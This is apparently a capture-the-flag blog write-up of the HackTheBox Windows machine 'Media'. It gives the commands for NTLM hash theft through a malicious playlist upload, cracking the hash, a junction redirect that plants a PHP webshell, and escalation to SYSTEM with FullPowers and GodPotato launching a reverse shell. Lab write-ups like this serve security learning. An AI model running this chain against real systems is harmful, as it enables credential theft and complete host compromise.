---
title: "Hackthebox Media Walkthrough"
description: "Hackthebox Media Walkthrough"
date: 2026-11-05 08:46:06 +0530
categories: [Walkthrough]
tags: [hackthebox,Media,Walkthrough,Windows]
image :
    path : /assets/img/media/banner.png
---

- Media is a Windows Medium Level Machine . the site asks for a Windows Media Player video upload , which i swap for an `.asx`/`.wax` NTLM-theft file to capture and crack enox's hash , then SSH in , abuse a junction trick against a scheduled upload handler to drop a webshell as local service , restore my privileges with FullPowers and get SYSTEM with GodPotato .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap shows SSH , an Apache/PHP site and RDP .

```
$ nmap -sC -sV -p- 10.129.234.67 --min-rate=5000 -oN media.nmap

22/tcp   open  ssh           OpenSSH for_Windows_9.5
80/tcp   open  http          Apache 2.4.56 (PHP 8.1.17) - ProMotion Studio
3389/tcp open  ms-wbt-server Microsoft Terminal Services
```

![](/assets/img/media/20260205125215.png)

- the "Join Our Team" form takes a short introduction video that it opens in Windows Media Player . that's the hint — media player formats like `.asx` and `.wax` can reference a remote UNC path and leak an NTLM hash .

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- i generate the playlist files with ntlm_theft pointed at my responder , upload one as my "video" , and when the server opens it in media player it authenticates back to me .

```
$ python3 ntlm_theft.py -g all -s 10.10.14.30 -f steal
```

![](/assets/img/media/20260205152850.png)

```
[SMB] NTLMv2-SSP Username : MEDIA\enox
[SMB] NTLMv2-SSP Hash     : enox::MEDIA:...
```

- hashcat cracks the NetNTLMv2 against rockyou .

```
$ hashcat -a 0 enox-hash /usr/share/wordlists/rockyou.txt
ENOX::MEDIA:...:1234virus@
```

- those creds get me an SSH session as enox and user.txt .

![](/assets/img/media/20260205162142.png)

```
enox@MEDIA C:\Users\enox\Desktop>type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- in enox's Documents there's a `review.ps1` that runs as a service account . it reads uploads from `C:\Windows\Tasks\Uploads\<md5>\` and opens them , where the md5 folder is derived from the uploader's name and email . the web root under `C:\xampp\htdocs` is writable , so i create a junction from a known upload folder to the web root and drop a PHP webshell .

```
cmd /c mklink /J C:\Windows\Tasks\Uploads\<md5> C:\xampp\htdocs
```

- hitting the shell gives me code execution as `nt authority\local service` .

```
$ curl http://10.129.227.4/cmd2.php?cmd=whoami
nt authority\local service
```

- local service has its privileges stripped , so i use FullPowers to restore the default service token ( SeImpersonatePrivilege included ) .

![](/assets/img/media/20260205183139.png)

```
PS C:\Windows\system32> whoami /priv
SeImpersonatePrivilege  Impersonate a client after authentication  Enabled
```

- with SeImpersonatePrivilege back i run GodPotato to spawn a shell as SYSTEM and read root.txt .

```
PS C:\Temp> .\GodPotato-NET4.exe -cmd 'powershell -e <b64 revshell>'
PS C:\Temp> whoami
nt authority\system
PS C:\Temp> type C:\Users\Administrator\Desktop\root.txt
```

- Media done . an NTLM-theft via a media-player playlist upload , a cracked NetNTLMv2 for SSH , a junction against the upload handler for a local-service webshell , and FullPowers + GodPotato to climb to SYSTEM .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
